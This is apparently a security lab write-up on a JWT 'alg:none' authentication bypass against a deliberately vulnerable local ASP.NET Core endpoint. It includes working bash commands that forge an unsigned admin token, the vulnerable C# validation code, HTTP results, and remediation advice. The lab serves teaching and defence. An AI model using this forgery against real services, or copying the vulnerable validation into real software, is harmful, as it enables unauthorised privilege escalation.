# JWT-02 — `alg:none` Authentication Bypass

## Overview

This lab demonstrates a JWT implementation flaw in which an application accepts unsigned JSON Web Tokens using the `none` algorithm.

An attacker can modify the JWT header to specify `alg: none`, alter security-sensitive claims such as the user's role, remove the cryptographic signature, and submit the forged token to a vulnerable endpoint.

The secure ASP.NET Core implementation rejects the unsigned token, while the deliberately vulnerable implementation accepts it and grants administrative access.

---

## Vulnerability

**Type:** JWT `alg:none` Authentication Bypass
**Impact:** Authentication / Authorization Bypass and Privilege Escalation
**Affected endpoint:** `GET /api/vulnerable/alg-none/admin`
**Secure endpoint:** `GET /api/admin`

A legitimate token uses:

```json
{
  "alg": "HS256",
  "typ": "JWT"
}
```

The attacker replaces the algorithm with:

```json
{
  "alg": "none",
  "typ": "JWT"
}
```

and removes the signature.

The resulting token has the following structure:

```text
HEADER.PAYLOAD.
```

The final `.` remains because a JWT consists of three components, but the signature component is empty.

---

## Legitimate JWT

The legitimate token issued to Alice uses the `HS256` signing algorithm.

Header:

```json
{
  "alg": "HS256",
  "typ": "JWT"
}
```

The payload contains a low-privileged role:

```text
role = User
```

The legitimate token is therefore cryptographically signed and identifies Alice as a regular user.

---

## Attack Scenario

The attacker authenticates normally and obtains a legitimate JWT.

Because JWT headers and payloads are Base64URL encoded rather than encrypted, the attacker can inspect their contents.

The attacker then:

1. changes the JWT algorithm from `HS256` to `none`;
2. changes the authorization claim from `User` to `Admin`;
3. removes the JWT signature;
4. submits the unsigned token to the vulnerable endpoint.

If the server trusts `alg:none` and does not require cryptographic signature verification, the forged claims can be accepted.

---

## Exploitation

### 1. Obtain a legitimate JWT

Authenticate as Alice:

```bash
curl -s -X POST http://localhost:5227/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"Password123!"}'
```

Store the returned access token:

```bash
TOKEN='JWT_HERE'
```

### 2. Split the JWT

```bash
HEADER=$(echo "$TOKEN" | cut -d '.' -f1)
PAYLOAD=$(echo "$TOKEN" | cut -d '.' -f2)
SIGNATURE=$(echo "$TOKEN" | cut -d '.' -f3)
```

The legitimate JWT follows:

```text
HEADER.PAYLOAD.SIGNATURE
```

### 3. Create an `alg:none` header

Create:

```json
{
  "alg": "none",
  "typ": "JWT"
}
```

and convert it to Base64URL:

```bash
NONE_HEADER=$(printf '%s' '{"alg":"none","typ":"JWT"}' | \
  base64 | tr -d '\n=' | tr '+/' '-_')
```

Verify:

```bash
echo "$NONE_HEADER" | tr '_-' '/+' | base64 -d 2>/dev/null
```

Expected result:

```json
{"alg":"none","typ":"JWT"}
```

### 4. Forge the administrative claim

Modify the legitimate payload:

```bash
ADMIN_PAYLOAD=$(echo "$PAYLOAD" | \
  tr '_-' '/+' | \
  base64 -d 2>/dev/null | \
  sed 's/"User"/"Admin"/' | \
  base64 | \
  tr -d '\n=' | \
  tr '+/' '-_')
```

The authorization claim changes from:

```text
User
```

to:

```text
Admin
```

### 5. Create the unsigned JWT

Combine the malicious header and modified payload without a signature:

```bash
NONE_TOKEN="$NONE_HEADER.$ADMIN_PAYLOAD."
```

The resulting structure is:

```text
alg:none header
       │
       ▼
HEADER.PAYLOAD.
               ↑
         empty signature
```

The attacker now possesses an unsigned JWT claiming administrative privileges.

---

## Secure Endpoint Verification

Submit the forged token to the correctly configured endpoint:

```bash
curl -i http://localhost:5227/api/admin \
  -H "Authorization: Bearer $NONE_TOKEN"
```

Result:

```text
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Bearer error="invalid_token",
error_description="The signature is invalid"
```

The ASP.NET Core JWT authentication pipeline correctly rejects the unsigned token.

This is the expected secure behavior.

---

## Vulnerable Implementation

The deliberately vulnerable service reads the JWT and explicitly accepts tokens declaring the `none` algorithm:

```csharp
var jwt = handler.ReadJwtToken(token);

if (!string.Equals(
        jwt.Header.Alg,
        "none",
        StringComparison.OrdinalIgnoreCase))
{
    return null;
}
```

The claims are subsequently converted into a `ClaimsPrincipal` without cryptographic verification:

```csharp
var identity = new ClaimsIdentity(
    jwt.Claims,
    authenticationType: "AlgNone"
);

return new ClaimsPrincipal(identity);
```

The implementation therefore trusts claims from an unsigned token.

---

## Vulnerable Endpoint Exploitation

First, a legitimate `HS256` token is submitted:

```bash
curl -i http://localhost:5227/api/vulnerable/alg-none/admin \
  -H "Authorization: Bearer $TOKEN"
```

Result:

```text
HTTP/1.1 401 Unauthorized
```

The endpoint was deliberately implemented to demonstrate acceptance of `alg:none`, so the `HS256` token is not processed by this vulnerable code path.

Now submit the forged unsigned token:

```bash
curl -i http://localhost:5227/api/vulnerable/alg-none/admin \
  -H "Authorization: Bearer $NONE_TOKEN"
```

Result:

```text
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Server: Kestrel
```

Administrative access is successfully obtained using an unsigned JWT.

---

## Result Comparison

| Token                          | Endpoint                         |             Result |
| ------------------------------ | -------------------------------- | -----------------: |
| Legitimate `HS256` Alice token | `/api/vulnerable/alg-none/admin` | `401 Unauthorized` |
| Forged `alg:none` Admin token  | `/api/admin`                     | `401 Unauthorized` |
| Forged `alg:none` Admin token  | `/api/vulnerable/alg-none/admin` |           `200 OK` |

The same forged token rejected by the secure authentication pipeline is accepted by the vulnerable implementation.

---

## Root Cause

The root cause is failure to enforce a trusted cryptographic policy when processing JWTs.

The application accepts an unsigned token because the token itself declares:

```json
"alg": "none"
```

Security-sensitive decisions must not be based solely on attacker-controlled JWT metadata.

The server must define which signing algorithms and keys are trusted and must require successful cryptographic validation before trusting claims.

---

## Impact

Successful exploitation can allow an attacker to create arbitrary JWT claims without knowing the server's signing key.

In this lab, the attacker forges:

```text
role = Admin
```

resulting in vertical privilege escalation.

In a real application, an attacker could potentially forge claims involving:

* user identity;
* administrative roles;
* permissions;
* tenant identifiers;
* account identifiers;
* authorization scopes.

The impact depends on which claims the application trusts for security decisions.

---

## Secure Behavior

The secure implementation requires signature validation:

```csharp
ValidateIssuerSigningKey = true;
```

and explicitly configures the expected signing key:

```csharp
IssuerSigningKey = new SymmetricSecurityKey(
    Encoding.UTF8.GetBytes(jwtSettings.Key));
```

Additional validation includes:

```csharp
ValidateIssuer = true;
ValidateAudience = true;
ValidateLifetime = true;
```

An unsigned `alg:none` token therefore fails authentication before its claims can be used for authorization.

---

## Remediation

Applications processing JWTs should:

* require cryptographic signature verification;
* explicitly define trusted algorithms server-side;
* reject unsigned JWTs;
* never trust the `alg` header as authorization to disable verification;
* validate the signing key;
* validate issuer and audience;
* validate token lifetime;
* use maintained JWT libraries rather than implementing token validation manually.

Authorization decisions should only use claims obtained after successful token validation.

---

## Security Classification

**Primary weakness:**

* **CWE-347 — Improper Verification of Cryptographic Signature**

Related security impact:

* Authentication bypass
* Authorization bypass
* Vertical privilege escalation

OWASP-related mapping:

* **OWASP API Security Top 10 2023 — API2:2023 Broken Authentication**
* **OWASP Top 10 — A07 Identification and Authentication Failures**

---

## Evidence

Screenshots demonstrating the secure and vulnerable behaviors are stored under:

```text
docs/screenshots/JWT-02/
```

Recommended evidence:

```text
01-secure-endpoint-rejects-alg-none.png
02-vulnerable-endpoint-accepts-alg-none.png
```

The first demonstrates that the correctly configured JWT validation pipeline rejects the unsigned token.

The second demonstrates successful administrative access using the same forged `alg:none` token against the deliberately vulnerable endpoint.

---

## Key Takeaway

> The JWT must not be allowed to decide whether its own authenticity needs to be verified.

The server must enforce its expected signing algorithm and cryptographic validation policy independently of attacker-controlled token metadata.

In this lab, the secure endpoint rejects the unsigned JWT with `401 Unauthorized`, while the vulnerable endpoint accepts the forged `Admin` claim and returns `200 OK`.
